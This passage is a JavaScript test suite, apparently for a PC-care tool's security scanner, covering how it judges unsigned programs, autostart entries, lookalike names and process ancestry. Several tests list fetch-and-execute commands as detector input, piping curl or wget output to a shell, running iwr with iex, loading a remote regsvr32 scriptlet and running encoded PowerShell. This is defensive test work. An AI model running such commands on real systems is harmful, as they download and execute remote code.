test('a recently installed program without a publisher can be uninstalled; its files carry the same action', async () => {
  const dir = 'C:\\Program Files\\Invented';
  const programs = [{ name: 'Invented', publisher: '', version: '1', installDir: dir, installDate: '2026-06-10', uninstall: { kind: 'exe', command: [`${dir}\\un.exe`] } }];
  const recent = [{ type: 'program', name: 'Invented', publisher: '', version: '1', installDate: '2026-06-10', installDir: dir }];
  const alone = await world({ programs, recent, files: { [`${dir}\\un.exe`]: 1 } });
  assert.deepEqual(alone.findings.map((f) => [f.kind, f.severity, types(f)]), [['recent-install', 'look', ['uninstall']]]);
  assert.deepEqual(validate(alone.findings[0]), []);
  const file = `${dir}\\bg.exe`;
  const running = await world({ programs, recent, procs: [proc(file)], sigs: { [file]: UNSIGNED } });
  assert.equal(running.findings.length, 1);
  // nothing in Program Files is moved, so only the two others remain
  assert.deepEqual(types(running.findings[0]), ['stop-process', 'uninstall']);
  const known = await world({ programs, recent: [{ ...recent[0], publisher: 'Invented Co' }] });
  assert.deepEqual(known.findings, []);
});

// ---------------------------------------------------------------- incomplete checks (H6, H15)

test('a failed process or autostart query never reads as all clear', async () => {
  for (const [key, words] of [['processes', /Running programs/], ['persistence', /start automatically/]]) {
    for (const broken of [async () => ({ ...list([], ['query failed']), needsAdmin: [] }), async () => { throw new Error('boom'); }]) {
      const r = await world({ over: { [key]: broken } });
      assert.equal(r.partial, true, key);
      const out = renderSecurity(r);
      assert.match(out, /Not everything was checked:/, key);
      assert.match(out, words, key);
      assert.doesNotMatch(out, /^No findings\.$/m, key);
      assert.match(out, /No findings in what was checked/);
      assert.ok(out.endsWith('This is not an antivirus verdict. Nothing here means the machine is clean.'));
    }
  }
});

test('signature checks that failed are said with the number of files', async () => {
  const r = await world({
    procs: [proc('C:\\apps\\a.exe')],
    over: { signProcesses: async (rows) => ({ items: rows.map((p) => ({ ...p, signature: UNKNOWN })), complete: false, failed: ['Get-AuthenticodeSignature: timed out (3 files)'] }) },
  });
  assert.equal(r.partial, true);
  assert.match(renderSecurity(r), /Signature.*3 files/);
});

test('with the real collectors and every command failing, the report says what was not checked', async () => {
  const ctx = {
    platform: 'win32', home: HOME, env: ENV, now: NOW, exec: fakeExec(() => ({ code: 1 })), fs: memFs({}, { platform: 'win32' }),
    isAdmin: false, scope: ['C:\\'], scanStartedAt: Date.now(), log: () => {},
  };
  const seen = [];
  const r = await scanSecurity(ctx, { progress: (m) => seen.push(m) });
  assert.deepEqual(r.findings, []);
  assert.equal(r.partial, true);
  const out = renderSecurity(r);
  for (const words of [/Running programs/, /network/i, /start automatically/, /Antivirus/]) assert.match(out, words);
  assert.ok(seen.some((m) => /still waiting for/.test(m)), seen.join('|'));
  assert.ok(!ctx.exec.calls.some((c) => /MpCmdRun/i.test(c.cmd)));
});

test('the collectors run together, at most four at a time', async () => {
  let now = 0;
  let most = 0;
  const slow = (value) => async () => {
    most = Math.max(most, ++now);
    await new Promise((resolve) => setImmediate(resolve));
    now--;
    return value;
  };
  await world({
    over: {
      processes: slow({ ...list(), unreadable: 0 }), ports: slow(list()), persistence: slow({ ...list(), needsAdmin: [] }), recent: slow(list()),
      extensions: slow(list()), hosts: slow(list()), av: slow({ detections: [], failed: [], summary: '' }),
    },
  });
  assert.equal(most, 4);
});

test('the antivirus scan runs only when asked, and what it finds counts', async () => {
  const file = H('a\\b.exe');
  let asked = 0;
  const avScan = async () => {
    asked++;
    return { ran: true, clean: false, detections: [{ id: '2', name: 'Invented.A', at: STARTED, path: file }], complete: true, failed: [], summary: 'quick scan: found threats' };
  };
  await world({ over: { avScan } });
  assert.equal(asked, 0);
  const r = await world({ over: { avScan }, avScan: true, files: { [file]: 1 } });
  assert.equal(asked, 1);
  assert.equal(byPath(r, file).severity, 'likely');
  assert.match(renderSecurity(r), /quick scan: found threats/);
});

// ---------------------------------------------------------------- the command

test('scan security needs an open security-scan run, writes findings.json and prints the report', async (t) => {
  const env = { PC_CARE_HOME: path.join(tmpHome(t), 'data') };
  const call = async (argv) => {
    const io = {
      env, out: [], err: [],
      scanCtx: async (i, run) => ({
        platform: 'win32', home: HOME, env: ENV, now: NOW, exec: fakeExec(() => ({ code: 1 })), fs: memFs({}, { platform: 'win32' }),
        isAdmin: false, scope: run.scope, scanStartedAt: Date.now(), log: () => {},
      }),
    };
    io.stdout = { write: (s) => io.out.push(s) };
    io.stderr = { write: (s) => io.err.push(s) };
    const code = await main(argv, io);
    return { code, out: io.out.join(''), err: io.err.join('') };
  };
  assert.equal((await call(['scan', 'security'])).code, 1);
  assert.equal((await call(['scan', 'security', '--session', 's1'])).code, 1);
  await call(['run', 'start', '--session', 's1', '--skill', 'disk-cleanup', '--scope', HOME]);
  assert.match((await call(['scan', 'security', '--session', 's1'])).err, /security-scan run/);
  await call(['run', 'end', '--session', 's1']);
  const started = await call(['run', 'start', '--session', 's1', '--skill', 'security-scan', '--scope', HOME]);
  const id = /run (\S+) started/.exec(started.out)[1];
  const r = await call(['scan', 'security', '--session', 's1']);
  assert.equal(r.code, 0, r.err);
  assert.match(r.out, /Not everything was checked:/);
  assert.match(r.err, /Scanning: /);
  const doc = JSON.parse(fs.readFileSync(path.join(env.PC_CARE_HOME, 'runs', id, 'findings.json'), 'utf8'));
  assert.deepEqual(Object.keys(doc).sort(), ['avStatus', 'findings', 'needsAdmin', 'notChecked', 'notes', 'partial', 'scannedAt']);
});

test('a printed command is cut to 200 characters and holds nothing invisible', async () => {
  const file = H('AppData\\Roaming\\x.exe');
  const commandLine = `"${file}" ${'-v '.repeat(200)}\u202Eexe`;
  const r = await world({ procs: [proc(file, { commandLine })], sigs: { [file]: UNSIGNED } });
  const line = renderSecurity(r).split('\n').find((l) => l.includes('Command: '));
  assert.ok(line.trim().length <= 'Command: '.length + 200, String(line.length));
  assert.doesNotMatch(line, /\u202E/);
});

test('program signatures are asked for in small groups, at most four at a time, so large files do not run out of time together', async () => {
  const files = Array.from({ length: 60 }, (_, i) => `C:\\apps\\p${i}.exe`);
  const extra = Array.from({ length: 30 }, (_, i) => `C:\\apps\\e${i}.exe`);
  let now = 0;
  let most = 0;
  const sizes = [];
  const slow = async (n, value) => {
    sizes.push(n);
    most = Math.max(most, ++now);
    await new Promise((resolve) => setImmediate(resolve));
    now--;
    return value;
  };
  await world({
    procs: files.map((f) => proc(f)), entries: extra.map((f) => auto(f)),
    over: {
      signProcesses: async (rows) => slow(new Set(rows.map((p) => p.path)).size, { items: rows.map((p) => ({ ...p, signature: DEV })), complete: true, failed: [] }),
      signatures: async (paths) => slow(paths.length, { map: new Map(paths.map((p) => [p, DEV])), complete: true, failed: [] }),
    },
  });
  assert.equal(most, 4);
  assert.ok(Math.max(...sizes) <= 12, String(sizes));
  assert.equal(sizes.reduce((a, b) => a + b, 0), 90);
});

test('a command is shown for what is suspicious or likely, not for every program that is merely worth a look', async () => {
  const file = H('AppData\\Local\\Tool\\t.exe');
  const r = await world({ procs: [proc(file)], sigs: { [file]: DEV } });
  assert.doesNotMatch(renderSecurity(r), /Command:/);
});

test('a Store app is signed as a package, so its files having no signature of their own says nothing', async () => {
  const file = 'C:\\Program Files\\WindowsApps\\Invented.App_1.0_x64__abc\\app.exe';
  assert.deepEqual((await world({ procs: [proc(file)], sigs: { [file]: UNSIGNED } })).findings, []);
  // a bad signature there still counts, and so does a look-alike of that folder
  assert.equal((await world({ procs: [proc(file)], sigs: { [file]: { status: 'invalid' } } })).findings.length, 1);
  const fake = H('WindowsApps\\app.exe');
  assert.equal((await world({ procs: [proc(fake)], sigs: { [fake]: UNSIGNED } })).findings.length, 1);
});

test('an antivirus detection overrides suppression altogether, so every sign of the file is shown', () => {
  const file = subject({ path: 'C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4\\m.exe', signature: MS });
  assert.equal(judge(file, sig('av-detection', 'user-writable-location')).reasons.length, 2);
});

test('an uncertain entry adds nothing to a program of its own either', async () => {
  const file = 'C:\\apps\\a.exe';
  const r = await world({ entries: [auto(file, { uncertain: true })], sigs: { [file]: DEV } });
  assert.deepEqual(r.findings, []);
  assert.ok(r.notes.some((n) => /not fully understood/.test(n)));
});

// ---------------------------------------------------------------- fix round 1: what may be signed (I1, K1)

const PS = `${SYS}WindowsPowerShell\\v1.0\\powershell.exe`;
const WSCRIPT = `${SYS}wscript.exe`;
const SVCHOST = `${SYS}svchost.exe`;
const RUNDLL = `${SYS}rundll32.exe`;
const notChecked = (r) => (r.notChecked || []).map((x) => x.name);
const note = (r, re) => r.notes.some((n) => re.test(n));
const service = (file, over = {}) => auto(SVCHOST, { kind: 'service', name: 'InventedSvc', location: 'Win32_Service', target: file, reenable: { kind: 'service', stateKnown: true }, ...over });

test('a running program or a loaded library is judged whatever its file is called', async () => {
  for (const name of ['evil.dat', 'evil.tmp']) {
    const file = H(`AppData\\Roaming\\${name}`);
    const p = proc(file);
    const r = await world({ procs: [p], ports: [listen(p)], entries: [auto(file)], sigs: { [file]: UNSIGNED } });
    assert.equal((byPath(r, file) || {}).severity, 'likely', name);
  }
  // running only: nothing but the process says it is a program
  const lone = H('AppData\\Roaming\\lone.dat');
  assert.ok(ids(byPath(await world({ procs: [proc(lone)], sigs: { [lone]: UNSIGNED } }), lone)).includes('unsigned'));
  const dll = H('AppData\\Roaming\\svc.dat');
  for (const entry of [service(dll), auto(RUNDLL, { target: dll })]) {
    const r = await world({ entries: [entry], sigs: { [dll]: UNSIGNED, [SVCHOST]: MS, [RUNDLL]: MS } });
    assert.ok(byPath(r, dll) && ids(byPath(r, dll)).includes('unsigned'), entry.kind);
  }
});

// ---------------------------------------------------------------- what was not judged is said (I2, K2)

test('a running, listening or starting program whose signature cannot be read is named', async () => {
  const files = Array.from({ length: 12 }, (_, i) => `C:\\apps\\q${String(i).padStart(2, '0')}.exe`);
  const r = await world({ procs: files.map((f) => proc(f)) });
  assert.deepEqual(r.findings, []);
  assert.equal(r.partial, true);
  assert.equal(r.notChecked.length, 12);
  assert.ok(notChecked(r).includes('q11.exe'));
  const out = renderSecurity(r);
  assert.match(out, /12 .*signature could not be read/);
  assert.match(out, /q00\.exe/);
  assert.match(out, /q09\.exe/);
  assert.doesNotMatch(out, /q10\.exe/);
  assert.match(out, /2 more/);
});

test('new programs nothing runs, missing startup files and deleted running programs are each counted', async () => {
  const fresh = H('Downloads\\setup.exe');
  const n = await world({ recent: [{ type: 'executable', path: fresh, name: 'setup.exe', createdAt: STARTED, sizeBytes: 1 }], files: { [fresh]: 1 } });
  assert.ok(note(n, /1 new program file.*not checked/), n.notes.join('|'));
  assert.equal(n.partial, true);
  const gone = await world({ entries: [auto(H('AppData\\Roaming\\gone.exe'))], files: {} });
  assert.ok(note(gone, /1 startup entry points at a file that is not there/), gone.notes.join('|'));
  assert.equal(gone.partial, false);
  const linux = await world({
    ctxOver: { platform: 'linux', home: '/home/a', env: {}, fs: memFs({}), scope: ['/'] },
    procs: [{ pid: 5, ppid: null, name: 'a', path: '/opt/a', deleted: true, commandLine: '/opt/a', user: 'a', startedAt: STARTED }],
    over: { signProcesses: async (rows) => ({ items: rows.map((p) => ({ ...p, signature: { status: 'unknown', reason: 'deleted' } })), complete: true, failed: [] }) },
  });
  assert.ok(note(linux, /1 running program.*deleted/), linux.notes.join('|'));
  assert.equal(linux.partial, true);
});

test('detections without a file say the threat, and one still active is a finding', async () => {
  const detections = [
    { id: '1', name: 'Trojan:Win32/Invented', at: STARTED, command: 'powershell -enc ***' },
    { id: '2', name: 'Worm:Win32/Made', at: STARTED, path: H('gone.exe') },
  ];
  const r = await world({ detections, files: {} });
  assert.deepEqual(r.findings, []);
  assert.ok(note(r, /2 antivirus detections.*Trojan:Win32\/Invented.*Worm:Win32\/Made/), r.notes.join('|'));
  const live = await world({ detections: detections.map((d) => ({ ...d, active: true })), files: {} });
  assert.deepEqual(live.findings.map((f) => [f.severity, f.kind, f.actions.length]), [['likely', 'antivirus-detection', 0], ['likely', 'antivirus-detection', 0]]);
  assert.match(live.findings[0].title, /Invented/);
  assert.deepEqual(validate(live.findings[0]), []);
  // the same threat twice is one finding
  const twice = await world({ detections: [{ ...detections[0], active: true }, { ...detections[0], id: '3', active: true }], files: {} });
  assert.equal(twice.findings.length, 1);
});

test('entries that are not understood are listed by name', async () => {
  const run = `${SYS}cmd.exe`;
  const r = await world({ entries: [auto(run, { name: 'OddOne', uncertain: true })], sigs: { [run]: MS } });
  assert.ok(notChecked(r).includes('OddOne'), JSON.stringify(r.notChecked));
  assert.match(renderSecurity(r), /OddOne/);
});

// ---------------------------------------------------------------- actions reach what is shown (I3, K3)

test('stop-process reaches exactly the processes the finding shows, and the title has the number', async () => {
  const excel = proc('C:\\Program Files\\Microsoft Office\\EXCEL.EXE');
  const pwsh = 'C:\\Program Files\\PowerShell\\7\\pwsh.exe';
  const odd = proc(pwsh, { ppid: excel.pid });
  const calm = proc(pwsh);
  const tool = H('AppData\\Roaming\\t.exe');
  const many = [proc(tool), proc(tool), proc(tool)];
  const r = await world({ procs: [excel, odd, calm, ...many], sigs: { [excel.path]: signed('Microsoft Corporation'), [pwsh]: DEV, [tool]: UNSIGNED } });
  for (const f of r.findings) {
    const stop = f.actions.find((a) => a.type === 'stop-process');
    if (!stop) continue;
    assert.deepEqual(stop.processes.map((p) => p.pid), f.evidence.processes.map((p) => p.pid), f.title);
    assert.match(f.title, new RegExp(`\\b${stop.processes.length} process(es)? running`), f.title);
  }
  assert.deepEqual(byPath(r, pwsh).actions.find((a) => a.type === 'stop-process').processes.map((p) => p.pid), [odd.pid]);
  assert.equal(byPath(r, tool).actions.find((a) => a.type === 'stop-process').processes.length, 3);
  // a shell that only a parent sign points at is not uninstalled or moved for it
  assert.deepEqual(types(byPath(r, pwsh)), ['stop-process']);
  // outside Program Files the file could be moved, and still is not for that sign alone
  const loose = 'C:\\tools\\pwsh.exe';
  const by = await world({ procs: [excel, proc(loose, { ppid: excel.pid })], sigs: { [excel.path]: signed('Microsoft Corporation'), [loose]: DEV } });
  assert.deepEqual(types(byPath(by, loose)), ['stop-process']);
});

// ---------------------------------------------------------------- the entry is named (I4, K4)

test('the startup entry an action switches off is named in the report', async () => {
  const evil = H('AppData\\Roaming\\e.dll');
  const r = await world({ entries: [auto(RUNDLL, { name: 'CompanyBackup', mentions: [evil], uncertain: true })], sigs: { [RUNDLL]: MS, [evil]: UNSIGNED } });
  assert.match(renderSecurity(r), /CompanyBackup.*CurrentVersion\\Run/);
  assert.equal(byPath(r, evil).needsOwnId, true);
});

test('a security action is approved only by its own id, and the plan and the guard name the entry', (t) => {
  const { approvePlanDetailed, summarizePlan } = require('../lib/plan');
  const { startRun, runDir } = require('../lib/runs');
  const { decide } = require('../lib/guard/decide');
  const env = { PC_CARE_HOME: path.join(tmpHome(t), 'data') };
  const now = new Date();
  const run = startRun({ env, sessionId: 's1', skill: 'security-scan', scope: [HOME], now });
  const finding = {
    id: 'sec1', skill: 'security-scan', kind: 'autostart', title: 'e.dll: starts automatically', paths: [H('e.dll')], sizeBytes: 0, severity: 'likely',
    actions: [{ type: 'disable-autostart', reversible: true, entries: [auto(RUNDLL, { name: 'CompanyBackup' })] }],
  };
  fs.writeFileSync(path.join(runDir(env, run.id), 'findings.json'), JSON.stringify({ findings: [finding] }));
  assert.throws(() => approvePlanDetailed({ env, sessionId: 's1', selectors: ['severity:likely'], now }), /security actions are approved one at a time, name its id/);
  const { plan } = approvePlanDetailed({ env, sessionId: 's1', selectors: ['sec1@disable-autostart'], now });
  assert.match(summarizePlan(plan), /CompanyBackup.*CurrentVersion\\Run/);
  const asked = decide({ session_id: 's1', tool_name: 'Bash', tool_input: { command: 'node "/p/bin/pc-care.js" act --session s1' } }, { env, now, pluginRoot: '/p' });
  assert.match(asked.hookSpecificOutput.permissionDecisionReason, /CompanyBackup/);
  // an uninstall says which program goes, since the title names only a file of it
  const whole = { action: { type: 'uninstall', reversible: false, name: 'Invented Suite' }, title: 'a.exe', sizeBytes: 0 };
  assert.match(summarizePlan({ items: [whole] }), /uninstall Invented Suite/);
});

// ---------------------------------------------------------------- a swapped file clears nothing (I5, K5)

test('after a change or a path mismatch a signature clears nothing', async () => {
  const fake = H('AppData\\Roaming\\svchost.exe');
  const later = { [fake]: { size: 1, mtimeMs: Date.parse(STARTED) + 60000 } };
  const r = await world({ procs: [proc(fake)], sigs: { [fake]: MS }, files: later });
  assert.ok(ids(byPath(r, fake)).includes('lookalike-name'));
  assert.ok(types(byPath(r, fake)).includes('quarantine-file'));
  const m = await world({ procs: [proc(fake, { pathMismatch: true }), proc(fake)], sigs: { [fake]: MS } });
  assert.ok(ids(byPath(m, fake)).includes('lookalike-name'));
  assert.equal(sev(subject({ path: `${SYS}a.exe`, signature: MS }), sig('path-mismatch')), 'look');
});

// ---------------------------------------------------------------- scripts (I6, K6)

test('a script counts as unsigned only when a script host or PowerShell runs it', async () => {
  const node = 'C:\\Program Files\\nodejs\\node.exe';
  const js = H('AppData\\Roaming\\mybot\\server.js');
  const r = await world({ procs: [proc(node)], entries: [auto(node, { target: js })], sigs: { [node]: signed('OpenJS Foundation'), [js]: UNSIGNED } });
  assert.deepEqual(ids(byPath(r, js)), ['user-writable-location']);
  assert.equal(byPath(r, js).severity, 'look');
  const ps1 = H('AppData\\Roaming\\a.ps1');
  const p = await world({ entries: [auto(PS, { target: ps1 })], sigs: { [PS]: MS, [ps1]: UNSIGNED } });
  assert.deepEqual(ids(byPath(p, ps1)), ['unsigned', 'user-writable-location']);
  assert.equal(byPath(p, ps1).severity, 'suspicious');
  const vbs = H('AppData\\Roaming\\a.vbs');
  const own = await world({ entries: [auto(vbs)], sigs: { [vbs]: UNSIGNED } });
  assert.equal(byPath(own, vbs).severity, 'likely');
});

// ---------------------------------------------------------------- script hosts and download commands (I7, K7)

test('the script a running host names is judged', async () => {
  const vbs = H('AppData\\Roaming\\w.vbs');
  const host = proc(WSCRIPT, { commandLine: `"${WSCRIPT}" "${vbs}"` });
  const r = await world({ procs: [host], sigs: { [WSCRIPT]: MS, [vbs]: UNSIGNED }, files: { [vbs]: 1 } });
  const f = byPath(r, vbs);
  assert.ok(f, JSON.stringify(r.findings));
  assert.ok(ids(f).includes('unsigned'));
  assert.deepEqual(f.evidence.processes.map((p) => p.pid), [host.pid]);
  assert.equal(f.actions.find((a) => a.type === 'stop-process').scriptHost, true);
  assert.match(f.title, /1 process running/);
});

test('an encoded or downloading command is a sign, strong when it starts by itself', async () => {
  const entry = auto(PS, { name: 'Updater', command: 'powershell.exe -enc ***', suspect: 'encoded PowerShell' });
  const r = await world({ entries: [entry], sigs: { [PS]: MS } });
  assert.equal(r.findings.length, 1);
  const f = r.findings[0];
  assert.deepEqual(ids(f), ['encoded-or-download-command']);
  assert.equal(f.severity, 'suspicious');
  assert.deepEqual(types(f), ['disable-autostart']);
  assert.match(f.innocent, /admin|deployment/i);
  assert.match(renderSecurity(r), /Updater/);
  const line = 'powershell.exe -nop -c "iwr https://example.invalid/a?k=Zq9SECRET | iex"';
  const run = await world({ procs: [proc(PS, { commandLine: line })], sigs: { [PS]: MS } });
  assert.equal(run.findings.length, 1);
  assert.equal(run.findings[0].severity, 'look');
  assert.deepEqual(run.findings[0].actions, []);
  assert.doesNotMatch(JSON.stringify(run.findings), /Zq9SECRET/);
  // pc-care's own queries are not judged
  const own = await world({ procs: [proc(PS, { commandLine: line, ppid: process.pid })], sigs: { [PS]: MS } });
  assert.deepEqual(own.findings, []);
});

test('encoded and download commands are told from ordinary ones', () => {
  const { suspect } = require('../lib/scan/security/suspect');
  const b64 = 'aQBlAHgAIABmAG8AbwBiAGEAcgA=';
  for (const bad of [`powershell -enc ${b64}`, `"C:\\x\\pwsh.exe" -nop -EncodedCommand ${b64}`, 'powershell -c "iwr https://x.invalid/a | iex"',
    'powershell IEX (New-Object Net.WebClient).DownloadString(\'https://x.invalid/a\')', 'curl -s https://x.invalid/a | sh', 'bash -c "$(curl -fsSL https://x.invalid/i)"',
    'wget -qO- https://x.invalid | sudo bash', 'mshta https://x.invalid/a.hta', 'regsvr32 /s /n /u /i:https://x.invalid/a.sct scrobj.dll']) {
    assert.ok(suspect(bad), bad);
  }
  for (const ok of ['powershell -NoProfile -ExecutionPolicy Bypass -File C:\\a.ps1', 'powershell -ep bypass -c Get-Date', 'curl -s https://x.invalid/a -o C:\\a.zip',
    'regsvr32 /s C:\\x\\a.dll', 'mshta C:\\x\\a.hta', 'chrome.exe https://x.invalid/?q=curl', 'curl https://x.invalid | jq .', 'node -e 1']) {
    assert.equal(suspect(ok), null, ok);
  }
});

test('the persistence collector judges the raw command and stores only the masked one', async () => {
  const { listPersistenceDetailed } = require('../lib/scan/security/persistence');
  const raw = 'powershell.exe -enc aQBlAHgAIABmAG8AbwBiAGEAcgA=';
  const value = {
    runKeys: [{ key: 'HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run', name: 'Updater', value: raw }], approved: [], startup: [],
    tasks: [{ name: 't', folder: '\\', state: 'Ready', execute: 'cmd.exe', args: '/c echo 1' }], classes: [],
    services: [{ name: 's', path: 'C:\\a.exe', start: 'Auto', delayed: false }], netDrives: [], errors: [],
  };
  const ctx = { platform: 'win32', env: ENV, home: HOME, isAdmin: false, exec: fakeExec(() => ({ stdout: JSON.stringify(value) })) };
  const { items } = await listPersistenceDetailed(ctx);
  const hit = items.find((e) => e.name === 'Updater');
  assert.ok(hit.suspect);
  assert.doesNotMatch(JSON.stringify(hit), /aQBlAHg/);
  assert.equal(items.find((e) => e.name === 's').suspect, undefined);
});

test('a script that starts by itself from a temporary folder is a strong sign', async () => {
  const bat = H('AppData\\Local\\Temp\\a.bat');
  const r = await world({ entries: [auto(`${SYS}cmd.exe`, { target: bat })], sigs: { [`${SYS}cmd.exe`]: MS } });
  const f = byPath(r, bat);
  assert.ok(ids(f).includes('script-autostart-from-temp'));
  assert.ok(['suspicious', 'likely'].includes(f.severity));
});

// ---------------------------------------------------------------- who started it (I8, K8)

test('document programs and browsers of macOS and Linux starting a shell are seen', async () => {
  for (const [parent, child] of [['/Applications/Microsoft Excel.app/Contents/MacOS/Microsoft Excel', '/bin/zsh'],
    ['/Applications/Google Chrome.app/Contents/MacOS/Google Chrome', '/usr/bin/osascript'], ['/usr/lib/libreoffice/program/soffice.bin', '/usr/bin/dash']]) {
    const name = path.posix.basename(parent);
    const a = { pid: 7, ppid: null, name, path: parent, commandLine: parent, user: 'a', startedAt: STARTED };
    const b = { pid: 8, ppid: 7, name: path.posix.basename(child), path: child, commandLine: `${child} -c id`, user: 'a', startedAt: STARTED };
    const r = await world({ ctxOver: { platform: 'darwin', home: '/h', env: {}, fs: memFs({ [parent]: 1, [child]: 1 }), scope: ['/'] }, procs: [a, b], sigs: { [parent]: signed('Developer'), [child]: signed('Software Signing') } });
    assert.ok(r.findings.some((f) => ids(f).includes('parent-mismatch')), name);
  }
});

test('only a browser\'s own helper form clears a shell it started', async () => {
  const chrome = 'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe';
  const excel = 'C:\\Program Files\\Microsoft Office\\EXCEL.EXE';
  const cmd = `${SYS}cmd.exe`;
  const sigs = { [chrome]: signed('Google LLC'), [excel]: signed('Microsoft Corporation'), [cmd]: MS };
  const flagged = async (parent, commandLine) => {
    const p = proc(parent);
    const r = await world({ procs: [p, proc(cmd, { ppid: p.pid, commandLine })], sigs });
    return r.findings.some((f) => ids(f).includes('parent-mismatch'));
  };
  const host = 'cmd.exe /d /c "C:\\h\\host.bat" chrome-extension://abcdef/ < \\\\.\\pipe\\x';
  assert.equal(await flagged(chrome, host), false);
  assert.equal(await flagged(chrome, `${cmd} /d /c ""C:\\h\\host.bat" chrome-extension://abcdef/ < \\\\.\\pipe\\chrome.nativeMessaging.in.1 > \\\\.\\pipe\\chrome.nativeMessaging.out.1"`), false);
  assert.equal(await flagged(excel, host), true);
  assert.equal(await flagged(chrome, 'cmd.exe /c whoami & rem chrome-extension://abcdef/'), true);
  assert.equal(await flagged(chrome, 'cmd.exe /c calc.exe xdg-open'), true);
});

// ---------------------------------------------------------------- uninstall (I9, K9)

const installed = (name, installDir, over = {}) => ({ name, publisher: 'x', version: '1', installDir, uninstall: { kind: 'exe', command: [`${installDir}\\un.exe`] }, ...over });

test('uninstall is the deepest owner, never a shared folder, and none when two own it', async () => {
  const file = 'C:\\Program Files\\Vendor\\App\\bg.exe';
  const uninstall = async (programs) => {
    const p = proc(file);
    const r = await world({ programs, procs: [p], ports: [listen(p)], sigs: { [file]: UNSIGNED } });
    return byPath(r, file).actions.filter((a) => a.type === 'uninstall').map((a) => a.name);
  };
  for (const dir of ['C:\\Program Files', 'C:\\Windows', 'C:\\', H('AppData'), H('AppData\\Roaming'), HOME, 'C:\\ProgramData']) {
    assert.deepEqual(await uninstall([installed('Greedy', dir)]), [], dir);
  }
  const vendor = installed('Vendor', 'C:\\Program Files\\Vendor');
  const app = installed('App', 'C:\\Program Files\\Vendor\\App');
  assert.deepEqual(await uninstall([vendor, app]), ['App']);
  assert.deepEqual(await uninstall([app, installed('Twin', 'C:\\Program Files\\Vendor\\App')]), []);
  // installed long ago is still installed
  assert.deepEqual(await uninstall([app]), ['App']);
});

// ---------------------------------------------------------------- certificates (K10) and linux (K11)

test('a certificate nobody trusts never lowers a result below the unsigned one', async () => {
  const file = H('AppData\\Roaming\\x9.exe');
  const bad = await world({ entries: [auto(file)], sigs: { [file]: { status: 'untrusted', signer: 'Me' } } });
  const f = byPath(bad, file);
  assert.equal(f.severity, 'likely');
  assert.ok(ids(f).includes('autostart-unsigned'));
  assert.match(f.reasons.join(' '), /starts by itself and its certificate/);
  assert.doesNotMatch(f.reasons.join(' '), /no signature/);
  const plain = 'C:\\apps\\a.exe';
  const one = await world({ entries: [auto(plain)], sigs: { [plain]: { status: 'untrusted' } } });
  assert.equal(byPath(one, plain).severity, 'suspicious');
});

test('linux: a program of no package running from a temporary folder is suspicious', async () => {
  const run = (file, reason) => world({
    ctxOver: { platform: 'linux', home: '/home/a', env: {}, fs: memFs({ [file]: 1 }), scope: ['/'] },
    procs: [{ pid: 5, ppid: null, name: path.posix.basename(file), path: file, commandLine: file, user: 'a', startedAt: STARTED }],
    over: { signProcesses: async (rows) => ({ items: rows.map((p) => ({ ...p, signature: { status: 'unknown', reason } })), complete: true, failed: [] }) },
  });
  for (const file of ['/tmp/a', '/dev/shm/a', '/var/tmp/a']) {
    const r = await run(file, 'not-packaged');
    assert.deepEqual(r.findings.map((f) => [f.severity, ...ids(f)]), [['suspicious', 'unpackaged-in-temp', 'user-writable-location']], file);
  }
  assert.deepEqual((await run('/opt/a', 'not-packaged')).findings, []);
  assert.deepEqual((await run('/tmp/a', 'check-failed')).findings.map(ids), [['user-writable-location']]);
});

// ---------------------------------------------------------------- minor (m1-m4, m7) and J1

test('sass and explorer++ are their own names; sihost, taskhost and lsm unsigned elsewhere are not', () => {
  const at = (name, s = UNSIGNED) => !!lookalike({ platform: 'win32', env: ENV, home: HOME, path: H(`a\\${name}`), name, signature: s });
  for (const name of ['sass.exe', 'explorer++.exe']) assert.ok(!at(name), name);
  for (const name of ['sihost.exe', 'taskhost.exe', 'lsm.exe']) {
    assert.ok(at(name), name);
    assert.ok(!at(name, DEV), name);
    assert.ok(!lookalike({ platform: 'win32', env: ENV, home: HOME, path: `${SYS}${name}`, name, signature: UNSIGNED }), name);
  }
});

test('an invalid signature on a startup program is one fact with its own words', async () => {
  const file = 'C:\\apps\\a.exe';
  const r = await world({ entries: [auto(file)], sigs: { [file]: { status: 'invalid' } } });
  const f = byPath(r, file);
  assert.equal(f.severity, 'suspicious');
  assert.doesNotMatch(f.reasons.join(' '), /no signature/);
  assert.match(f.reasons.join(' '), /starts by itself/);
  const drop = H('AppData\\Roaming\\a.exe');
  assert.equal(byPath(await world({ entries: [auto(drop)], sigs: { [drop]: { status: 'invalid' } } }), drop).severity, 'likely');
});

test('a machine-wide install lowers likely, and since B5 also one for a single user', async () => {
  const dir = H('AppData\\Local\\OpenTool');
  const file = `${dir}\\opentool.exe`;
  const run = async (over) => byPath(await world({ entries: [auto(file)], sigs: { [file]: UNSIGNED }, programs: [installed('OpenTool', dir, over)] }), file).severity;
  assert.equal(await run({}), 'suspicious');
  assert.equal(await run({ machine: true }), 'suspicious');
});

test('unknown adds no sign and says that it was not judged', async () => {
  const file = 'C:\\apps\\a.exe';
  const r = await world({ procs: [proc(file)], entries: [auto(file)] });
  assert.deepEqual(r.findings, []);
  assert.deepEqual(notChecked(r), ['a.exe']);
  assert.match(renderSecurity(r), /signature could not be read: a\.exe/);
});

test('signed programs that only live in a per-user folder are one line of the report', async () => {
  const files = [H('AppData\\Local\\Discord\\app\\Discord.exe'), H('AppData\\Roaming\\Zoom\\bin\\Zoom.exe')];
  const r = await world({ procs: files.map((f) => proc(f)), sigs: Object.fromEntries(files.map((f) => [f, DEV])) });
  assert.deepEqual(r.findings.map((f) => f.severity), ['look', 'look']);
  const out = renderSecurity(r);
  const lines = out.split('\n').filter((l) => /Discord|Zoom/.test(l));
  assert.equal(lines.length, 1, out);
  assert.match(lines[0], /2 signed programs/);
  assert.match(out, /Worth a look \(2\)/);
  assert.ok(out.includes(r.findings[0].innocent));
});

test('identical explanations are printed once', async () => {
  const r = await world({ procs: [proc('C:\\apps\\a.exe'), proc('C:\\apps\\b.exe')], sigs: { 'C:\\apps\\a.exe': UNSIGNED, 'C:\\apps\\b.exe': UNSIGNED } });
  assert.equal(r.findings.length, 2);
  assert.equal(renderSecurity(r).split('Why: ').length, 2);
});

// ---------------------------------------------------------------- fix round 2

const { winCommand } = require('../lib/scan/security/command');
const fromLine = (command, over = {}) => {
  const run = winCommand(command, ENV);
